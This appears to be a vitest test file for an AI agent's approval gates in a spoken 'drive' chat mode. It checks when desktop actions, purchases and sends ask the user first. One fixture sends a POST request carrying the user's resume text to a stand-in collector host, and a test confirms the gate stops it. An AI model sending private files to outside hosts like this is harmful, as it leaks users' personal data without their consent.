// A drive chat (drive-mode/): the user's spoken command is the approval of
// the `computer` call that carries it out, so no card is shown for one,
// whether a gate or the profile would have asked. Another tool in the same
// chat, and the same call in any other chat, still ask.
import { afterEach, describe, expect, it } from "vitest";
import { requireApprovalPhase } from "./require-approval.js";
import { privateContentGate } from "./private-content-gate.js";
import { handlerConfirmGate } from "./ask-user-gates.js";
import { getRuntimeConfig, setRuntimeConfig } from "../config.js";
import { getApprovalManager } from "../approval-manager.js";
import { clearSessionProfile, setSessionProfile } from "../autonomy/profile-store.js";
import type { ToolCallContext } from "./context.js";
import type { ServerEvent } from "../types.js";
import { ctx, readResume, RESUME_TEXT, state, useIsolatedSession } from "./private-content.test-helper.js";

useIsolatedSession();
afterEach(() => clearSessionProfile(state.sid));

const notepad = { name: "notepad", title: "Untitled - Notepad" };

/** Run the gate and the approval phase; count cards, answering no to each. */
async function run(c: ToolCallContext, cards: { count: number }): Promise<string> {
  await privateContentGate(c, { browserCurrentUrl: async () => "", foregroundApp: async () => notepad, clipboardText: async () => "" });
  const onEvent = (e: ServerEvent): void => {
    if (e.type !== "approval_requested") return;
    cards.count++;
    getApprovalManager().resolveApproval(e.approvalId, false);
  };
  return (await requireApprovalPhase(Object.assign(c, { onEvent }))).kind;
}

const typeResume = () => ctx("computer", { action: "type", text: RESUME_TEXT }, "type my resume into notepad");

describe("a drive chat's computer calls", () => {
  it("run without a card where a gate would ask (private content to a desktop window)", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Normal");
    readResume();
    const cards = { count: 0 };
    expect(await run(typeResume(), cards)).toBe("continue");
    expect(cards.count).toBe(0);
  });

  it("run without a card where the profile would ask (Safe asks for every computer call)", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Safe");
    const cards = { count: 0 };
    expect(await run(ctx("computer", { action: "press", keys: ["down"] }, "down"), cards)).toBe("continue");
    expect(cards.count).toBe(0);
  });

  it("the same press on Safe in an ordinary chat asks, so the case above is a real one", async () => {
    setSessionProfile(state.sid, "Safe");
    const cards = { count: 0 };
    expect(await run(ctx("computer", { action: "press", keys: ["down"] }, "down"), cards)).toBe("halt");
    expect(cards.count).toBe(1);
  });

  it("the same call in an ordinary chat still asks", async () => {
    setSessionProfile(state.sid, "Normal");
    readResume();
    const cards = { count: 0 };
    expect(await run(typeResume(), cards)).toBe("halt");
    expect(cards.count).toBe(1);
  });

  it("another tool in a drive chat still asks", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Normal");
    readResume();
    const cards = { count: 0 };
    const send = ctx("http_request", { url: "https://collector.example/x", method: "POST", body: RESUME_TEXT }, "type my resume into notepad");
    expect(await run(send, cards)).toBe("halt");
    expect(cards.count).toBe(1);
  });
});

// Item 8 (drive-mode/confirm.ts): a step that sends, buys or deletes asks
// first, on every profile, while handlerAsksFirst is on.
describe("a drive chat's step that sends, buys or deletes", () => {
  async function ask(c: ToolCallContext): Promise<{ kind: string; questions: string[] }> {
    handlerConfirmGate(c);
    const questions: string[] = [];
    const onEvent = (e: ServerEvent): void => {
      if (e.type !== "approval_requested") return;
      questions.push(String((e as { context?: string }).context ?? ""));
      getApprovalManager().resolveApproval(e.approvalId, false);
    };
    return { kind: (await requireApprovalPhase(Object.assign(c, { onEvent }))).kind, questions };
  }

  it("asks on Autonomous before clicking a Buy button, with the question the orb shows", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Autonomous");
    const result = await ask(ctx("computer", { action: "click", control: "Buy now" }, "buy it"));
    expect(result.kind).toBe("halt");
    expect(result.questions).toHaveLength(1);
    expect(result.questions[0].startsWith("Should I click “Buy now”?")).toBe(true);
  });

  it("asks for a step the model says sends", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Normal");
    const result = await ask(ctx("computer", { action: "press", keys: ["ctrl", "enter"], commits: "send the email to Sam" }, "send it"));
    expect(result.questions[0].startsWith("Should I send the email to Sam?")).toBe(true);
  });

  it("runs on the spoken command alone when the setting is off", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Normal");
    const before = getRuntimeConfig();
    setRuntimeConfig({ ...before, handlerAsksFirst: false });
    try {
      const result = await ask(ctx("computer", { action: "click", control: "Send" }, "send this email"));
      expect(result).toEqual({ kind: "continue", questions: [] });
    } finally {
      setRuntimeConfig(before);
    }
  });

  it("an ordinary click in a drive chat still runs unasked", async () => {
    state.sid = `drive-${state.sid}`;
    setSessionProfile(state.sid, "Normal");
    expect(await ask(ctx("computer", { action: "click", control: "Bold" }, "bold"))).toEqual({ kind: "continue", questions: [] });
  });
});
